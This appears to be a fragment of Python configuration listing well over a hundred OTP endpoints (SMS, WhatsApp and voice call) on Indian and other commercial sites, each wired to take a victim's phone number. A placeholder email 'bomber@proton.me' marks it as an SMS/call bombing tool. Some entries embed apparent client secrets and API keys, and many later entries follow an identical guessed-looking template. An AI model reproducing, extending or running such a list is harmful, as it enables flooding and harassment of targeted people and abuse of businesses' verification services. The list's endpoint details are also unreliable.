{'name': 'www.dineout.co.in', 'url': 'https://www.dineout.co.in/xhrajaxrequest/user_signup', 'method': 'POST', 'headers': {'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8'}, 'data': "REDACTED; fields=['email', 'phone']"},
{'name': 'www.angelbroking.com', 'url': 'https://www.angelbroking.com/form-gateways/oda-form.php', 'method': 'POST', 'headers': {'Content-Type': 'application/x-www-form-urlencoded'}, 'data': "REDACTED; fields=['mobile', 'city', 'web_placement_id', 'ref_url', 'page_url']"},
{'name': 'itrade.angelbroking.com', 'url': 'https://itrade.angelbroking.com/ClientInfo/AngelBrokingParameters?id=tyn&city=UHVuZQ==&name=U3Bhcmt5IEhhY2tlcg==&mobile=OTUxOTg3NDcwNA==&cms_id=3944368&page_url=aHR0cHM6Ly93d3cuYW5nZWxicm9raW5nLmNvbS9vcGVuLWRlbWF0LWFjY291bnQ%2FdXRtX3NvdXJjZT13ZWImdXRtX21lZGl1bT1vcmdhbmlj&isotp=WQ%3D%3D', 'method': 'GET'},
{'name': 'itrade.angelbroking.com', 'url': 'https://itrade.angelbroking.com/?utm_source=web&utm_medium=organic&page_url=https%3A%2F%2Fwww.angelbroking.com%2Fopen-demat-account%3Futm_source%3Dweb%26utm_medium%3Dorganic&cms_id=3944368', 'method': 'GET'},
{'name': 'asvmfaizabad.org', 'url': 'http://asvmfaizabad.org/register.php', 'method': 'POST', 'headers': {'Content-Type': 'application/x-www-form-urlencoded'}, 'data': "REDACTED; fields=['sclass', 'sphone', 'spassword', 'ssection', 'submit']"},
     {'name': 'MagicBricks Call', 'kind': 'call', 'url': 'https://api.magicbricks.com/bricks/verifyOnCall.html', 'method': 'GET', 'headers': {}, 'params': lambda phone: {'mobile': phone}},
    {'name': 'Makaan Call', 'kind': 'call', 'url': 'https://www.makaan.com/apis/nc/sendOtpOnCall/16257065/{phone}', 'method': 'GET', 'headers': {}, 'params': lambda phone: {'callType': 'otpOnCall'}},
    {'name': 'RealEstateIndia Call', 'kind': 'call', 'url': 'https://www.realestateindia.com/mobile-script/indian_mobile_verification_form.php', 'method': 'POST', 'headers': {'Content-Type': 'application/x-www-form-urlencoded', 'X-Requested-With': 'XMLHttpRequest', 'Referer': 'https://www.realestateindia.com/thanks.php?newreg'}, 'data': lambda phone: {'action_id': 'call_to_otp', 'mob_num': phone, 'member_id': '1547045'}},
    {'name': 'Careers360 Call', 'kind': 'call', 'url': 'https://www.careers360.com/ajax/no-cache/user/otp-send', 'method': 'POST', 'headers': {'Content-Type': 'application/x-www-form-urlencoded', 'X-Requested-With': 'XMLHttpRequest', 'Referer': 'https://www.careers360.com/'}, 'data': lambda phone: {'mobile_number': phone, 'method': 'call', 'uid': '12692588'}},
    {'name': 'Doubtnut Call', 'kind': 'call', 'url': 'https://micro.doubtnut.com/otp/send-call', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'phone': phone}},
    {'name': 'HealthKart Voice', 'kind': 'call', 'url': 'https://api.healthkart.com/api/user/validate/voice/1/', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone}},
    {'name': 'Apollo247 Call', 'kind': 'call', 'url': 'https://apigateway.apollo247.in/auth-service/getOTPOnCall', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobileNumber': phone}},
    {'name': 'ScoreFPLabs Voice', 'kind': 'call', 'url': 'https://score.fplabs.tech/score/v1/user/otp/mobile/send/voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone}},
    {'name': 'Cityflo Call', 'kind': 'call', 'url': 'https://api.cityflo.com/api/v2/users/auth/otp-via-call/', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile_number': phone}},
    {'name': 'MyJar Call', 'kind': 'call', 'url': 'https://prod.myjar.app/v2/api/auth/sendOTP/call?phoneNumber=+91{phone}', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {}},
    {'name': 'JagranJosh Call', 'kind': 'call', 'url': 'https://id.jagreward.com/member/verify-mobile/{phone}/', 'method': 'GET', 'headers': {}, 'params': lambda phone: {}},
    {'name': 'Sampingan Call', 'kind': 'call', 'url': 'https://srv3.sampingan.co.id/auth/generate-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'countryCode': '+91', 'phoneNumber': phone}},
    {'name': 'Nathabit WA', 'kind': 'wa', 'url': 'https://authorize.api.nathabit.in/v2/auth/v2/app/no/opt/', 'method': 'POST', 'headers': {'Content-Type': 'application/json', 'User-Agent': 'okhttp/4.9.2'}, 'data': lambda phone: {'phone': phone, 'send_on_whatsapp': True, 'address_consent': True}},
    {'name': 'Cuemath WA', 'kind': 'wa', 'url': 'https://www.cuemath.com/api/v4/parents/', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'intl_mobile': {'phone': phone}, 'notify': ['notify_on_whatsapp'], 'phone': phone, 'email': 'bomber@proton.me', 'full_name': 'Test User', 'timezone': 'Asia/Calcutta', 'notify_through': 'notify_on_whatsapp', 'form_fields': 'full_name,email,intl_mobile'}},
    {'name': 'RedBus WA', 'kind': 'wa', 'url': 'https://m.redbus.in/api/getOtp', 'method': 'GET', 'headers': {}, 'params': lambda phone: {'number': phone, 'cc': '91', 'whatsAppOpted': 'true'}},
    {'name': 'Tokko WA', 'kind': 'wa', 'url': 'https://api.tokko.io/graphql', 'method': 'POST', 'headers': {'Content-Type': 'application/json', 'x-tokko-api-client': 'merchant_web', 'x-tokko-api-client-version': '4.5.1'}, 'data': lambda phone: {'query': 'mutation($p:String!){generateOTP(phoneNumber:$p,hashCode:"",channel:WHATSAPP,userType:MERCHANT){__typename}}', 'variables': {'p': '+91' + phone}}},
    {'name': 'Sayurbox WA', 'kind': 'wa', 'url': 'https://www.sayurbox.com/graphql/v1?deduplicate=1', 'method': 'POST', 'headers': {'Content-Type': 'application/json', 'x-sbox-tenant': 'sayurbox', 'x-bundle-revision': '6.0'}, 'data': lambda phone: {'query': 'mutation($d:String!,$i:String!){generateOTP(destinationType:$d,identity:$i){__typename}}', 'variables': {'d': 'whatsapp', 'i': '+91' + phone}}},
    {'name': 'BukuWarung WA', 'kind': 'wa', 'url': 'https://api-v2.bukuwarung.com/api/v2/auth/otp/send', 'method': 'POST', 'headers': {'Content-Type': 'application/json', 'x-app-version-name': 'android', 'x-app-version-code': '3001', 'buku-origin': 'tokoko-web', 'Origin': 'https://tokoko.id'}, 'data': lambda phone: {'action': 'LOGIN_OTP', 'countryCode': '+91', 'deviceId': 'test-1', 'method': 'WA', 'phone': phone, 'clientId': '2e3570c6-317e-4524-b284-980e5a4335b6', 'clientSecret': 'S81VsdrwNUN23YARAL54MFjB2JSV2TLn'}},
    {'name': 'Carsome WA', 'kind': 'wa', 'url': 'https://www.carsome.id/website/login/sendSMS', 'method': 'POST', 'headers': {'Content-Type': 'application/json', 'x-language': 'in', 'country': 'IN'}, 'data': lambda phone: {'username': phone, 'optType': 1}},
    {'name': 'Shiprocket SMS', 'kind': 'sms', 'url': 'https://apiv2.shiprocket.in/v1/auth/login/quick', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'device_id': 'LQ3.981019.001'}},
    {'name': 'HealthKart SMS', 'kind': 'sms', 'url': 'https://www.healthkart.com/veronica/user/validate/1/{phone}/signup?plt=1&st=1', 'method': 'GET', 'headers': {}, 'params': lambda phone: {}},
    {'name': 'MeeHelp SMS', 'kind': 'sms', 'url': 'https://meehelp.co.in/api/customer/msgDispatch', 'method': 'GET', 'headers': {'User-Agent': 'Dart/3.9 (dart:io)'}, 'params': lambda phone: {'phone_number': phone, 'key': 'AjSfg9FGDuo', 'API_KEY': '70FF52C593B828281A'}},
    {'name': 'NNNow Flash', 'kind': 'sms', 'url': 'https://api.nnnow.com/m/mobapi/otp/generateOtp/v1/flash', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobileNumber': phone}},
    {'name': 'TenderCuts SMS', 'kind': 'sms', 'url': 'https://api.tendercuts.in/otp/v2/generate/', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone}},
    {'name': 'CountryDelight SMS', 'kind': 'sms', 'url': 'https://api.countrydelight.in/api/auth/new_request_otp/?format=json', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone}},
    {'name': 'SugarCosmetics SMS', 'kind': 'sms', 'url': 'https://prod.api.sugarcosmetics.com/users/prod/v2/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone}},
    {'name': 'Mamaearth SMS', 'kind': 'sms', 'url': 'https://api.mamaearth.in/v1/auth/initiateSignup', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'country_code': '91'}},
    {'name': 'CureSkin SMS', 'kind': 'sms', 'url': 'https://api.cureskin.com/api/parse/functions/requestOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'phone': phone}},
    {'name': 'Wakefit SMS', 'kind': 'sms', 'url': 'https://api.wakefit.co/api/consumer-sms-otp/', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone}},
    {'name': 'Entri SMS', 'kind': 'sms', 'url': 'https://entri.app/api/v3/users/check-phone/', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'phone': phone}},
    {'name': 'Apna SMS', 'kind': 'sms', 'url': 'https://production.apna.co/api/userprofile/v1/otp/', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone}},
    {'name': 'Moglix SMS', 'kind': 'sms', 'url': 'https://apinew.moglix.com/nodeApi/v1/login/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'phone': phone, 'countryCode': '91'}},
    {'name': 'DealShare SMS', 'kind': 'sms', 'url': 'https://www.dealshare.in/api/1.0/get-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone}},
    {'name': 'Khatabook SMS', 'kind': 'sms', 'url': 'https://api.khatabook.com/v1/auth/request-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'phone': phone, 'countryCode': '+91'}},
    {'name': 'PocketFM SMS', 'kind': 'sms', 'url': 'https://api.pocketfm.in/v2/user_api/user.send_otp?phone_number=+91{phone}', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {}},
    {'name': 'KukuFM SMS', 'kind': 'sms', 'url': 'https://kukufm.com/api/v1.0/users/auth/send-otp/', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'phone': phone}},
    {'name': 'Vedantu SMS', 'kind': 'sms', 'url': 'https://user.vedantu.com/user/preLoginVerification', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'phoneCode': '+91', 'phoneNumber': phone, 'ver': '11.345'}},
    {'name': 'LudoSupreme SMS', 'kind': 'sms', 'url': 'https://app.ludosupreme.com/v1.0/user/requestSignupOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone}},
    {'name': 'RummyTime SMS', 'kind': 'sms', 'url': 'https://api.rummytime.com/api/auth/generateOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone}},
    {'name': 'TataPlay SMS', 'kind': 'sms', 'url': 'https://www.tataplay.com/inception-pack/otp/resend-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone}},
    {'name': 'Lenskart SMS', 'kind': 'sms', 'url': 'https://api.lenskart.com/v2/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json', 'x-api-client': 'mobilesite', 'Origin': 'https://www.lenskart.com'}, 'data': lambda phone: {'telephone': phone}},
    {'name': 'FloMattress SMS', 'kind': 'sms', 'url': 'https://cod.flomattress.com/api/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/x-www-form-urlencoded'}, 'data': lambda phone: {'number': phone, 'store': 'hushbedding.myshopify.com'}},
    {'name': 'Cilory SMS', 'kind': 'sms', 'url': 'https://www.cilory.com/app/w/auth/soft', 'method': 'POST', 'headers': {'Content-Type': 'application/json;charset=UTF-8', 'Origin': 'https://www.cilory.com'}, 'data': lambda phone: {'mobile': phone}},
    {'name': 'Bikayi SMS', 'kind': 'sms', 'url': 'https://api.bikayi.app/api/v1/otp/send', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'phone': phone}},
    {'name': 'Zepto SMS', 'kind': 'sms', 'url': 'https://api.zeptonow.com/api/v2/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'phone': '+91' + phone}},
    {'name': 'Licious SMS', 'kind': 'sms', 'url': 'https://www.licious.in/api/v1/auth/otp/send?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'Licious WhatsApp', 'kind': 'wa', 'url': 'https://www.licious.in/api/v1/auth/otp/send?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'Licious Call', 'kind': 'call', 'url': 'https://www.licious.in/api/v1/auth/otp/send?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'FreshToHome SMS', 'kind': 'sms', 'url': 'https://www.freshtohome.com/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'FreshToHome WhatsApp', 'kind': 'wa', 'url': 'https://www.freshtohome.com/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'FreshToHome Call', 'kind': 'call', 'url': 'https://www.freshtohome.com/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'Zappfresh SMS', 'kind': 'sms', 'url': 'https://www.zappfresh.com/api/v1/customer/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'Zappfresh WhatsApp', 'kind': 'wa', 'url': 'https://www.zappfresh.com/api/v1/customer/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'Zappfresh Call', 'kind': 'call', 'url': 'https://www.zappfresh.com/api/v1/customer/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'MilkBasket SMS', 'kind': 'sms', 'url': 'https://api.milkbasket.com/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'MilkBasket WhatsApp', 'kind': 'wa', 'url': 'https://api.milkbasket.com/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'MilkBasket Call', 'kind': 'call', 'url': 'https://api.milkbasket.com/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'Otipy SMS', 'kind': 'sms', 'url': 'https://api.otipy.com/v1/users/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'Otipy WhatsApp', 'kind': 'wa', 'url': 'https://api.otipy.com/v1/users/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'Otipy Call', 'kind': 'call', 'url': 'https://api.otipy.com/v1/users/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'StarQuik SMS', 'kind': 'sms', 'url': 'https://www.starquik.com/api/v1/customer/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobileNumber': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'StarQuik WhatsApp', 'kind': 'wa', 'url': 'https://www.starquik.com/api/v1/customer/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobileNumber': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'StarQuik Call', 'kind': 'call', 'url': 'https://www.starquik.com/api/v1/customer/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobileNumber': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'TataCliq SMS', 'kind': 'sms', 'url': 'https://www.tatacliq.com/marketplacewebservices/v2/otp/send?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobileNumber': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'TataCliq WhatsApp', 'kind': 'wa', 'url': 'https://www.tatacliq.com/marketplacewebservices/v2/otp/send?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobileNumber': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'TataCliq Call', 'kind': 'call', 'url': 'https://www.tatacliq.com/marketplacewebservices/v2/otp/send?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobileNumber': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'Croma SMS', 'kind': 'sms', 'url': 'https://api.croma.com/auth/v1/otp/send?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobileNumber': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'Croma WhatsApp', 'kind': 'wa', 'url': 'https://api.croma.com/auth/v1/otp/send?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobileNumber': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'Croma Call', 'kind': 'call', 'url': 'https://api.croma.com/auth/v1/otp/send?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobileNumber': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'RelianceDigital SMS', 'kind': 'sms', 'url': 'https://www.reliancedigital.in/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobileNumber': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'RelianceDigital WhatsApp', 'kind': 'wa', 'url': 'https://www.reliancedigital.in/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobileNumber': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'RelianceDigital Call', 'kind': 'call', 'url': 'https://www.reliancedigital.in/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobileNumber': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'VijaySales SMS', 'kind': 'sms', 'url': 'https://www.vijaysales.com/api/v1/customer/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'VijaySales WhatsApp', 'kind': 'wa', 'url': 'https://www.vijaysales.com/api/v1/customer/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'VijaySales Call', 'kind': 'call', 'url': 'https://www.vijaysales.com/api/v1/customer/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'Westside SMS', 'kind': 'sms', 'url': 'https://www.westside.com/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'Westside WhatsApp', 'kind': 'wa', 'url': 'https://www.westside.com/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'Westside Call', 'kind': 'call', 'url': 'https://www.westside.com/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'MaxFashion SMS', 'kind': 'sms', 'url': 'https://www.maxfashion.in/in/en/login/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobileNumber': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'MaxFashion WhatsApp', 'kind': 'wa', 'url': 'https://www.maxfashion.in/in/en/login/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobileNumber': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'MaxFashion Call', 'kind': 'call', 'url': 'https://www.maxfashion.in/in/en/login/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobileNumber': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'Pantaloons SMS', 'kind': 'sms', 'url': 'https://www.pantaloons.com/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'Pantaloons WhatsApp', 'kind': 'wa', 'url': 'https://www.pantaloons.com/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'Pantaloons Call', 'kind': 'call', 'url': 'https://www.pantaloons.com/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'FabIndia SMS', 'kind': 'sms', 'url': 'https://www.fabindia.com/api/v1/customer/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'FabIndia WhatsApp', 'kind': 'wa', 'url': 'https://www.fabindia.com/api/v1/customer/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'FabIndia Call', 'kind': 'call', 'url': 'https://www.fabindia.com/api/v1/customer/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'Biba SMS', 'kind': 'sms', 'url': 'https://www.biba.in/api/v1/customer/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'Biba WhatsApp', 'kind': 'wa', 'url': 'https://www.biba.in/api/v1/customer/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'Biba Call', 'kind': 'call', 'url': 'https://www.biba.in/api/v1/customer/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'Manyavar SMS', 'kind': 'sms', 'url': 'https://www.manyavar.com/api/v1/customer/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'Manyavar WhatsApp', 'kind': 'wa', 'url': 'https://www.manyavar.com/api/v1/customer/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'Manyavar Call', 'kind': 'call', 'url': 'https://www.manyavar.com/api/v1/customer/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'WForWoman SMS', 'kind': 'sms', 'url': 'https://www.wforwoman.com/api/v1/customer/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'WForWoman WhatsApp', 'kind': 'wa', 'url': 'https://www.wforwoman.com/api/v1/customer/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'WForWoman Call', 'kind': 'call', 'url': 'https://www.wforwoman.com/api/v1/customer/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'BlueStone SMS', 'kind': 'sms', 'url': 'https://www.bluestone.com/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'BlueStone WhatsApp', 'kind': 'wa', 'url': 'https://www.bluestone.com/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'BlueStone Call', 'kind': 'call', 'url': 'https://www.bluestone.com/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'KalyanJewellers SMS', 'kind': 'sms', 'url': 'https://www.kalyanjewellers.net/api/v1/customer/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'KalyanJewellers WhatsApp', 'kind': 'wa', 'url': 'https://www.kalyanjewellers.net/api/v1/customer/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'KalyanJewellers Call', 'kind': 'call', 'url': 'https://www.kalyanjewellers.net/api/v1/customer/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'MalabarGold SMS', 'kind': 'sms', 'url': 'https://www.malabargoldanddiamonds.com/api/v1/customer/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'MalabarGold WhatsApp', 'kind': 'wa', 'url': 'https://www.malabargoldanddiamonds.com/api/v1/customer/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'MalabarGold Call', 'kind': 'call', 'url': 'https://www.malabargoldanddiamonds.com/api/v1/customer/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
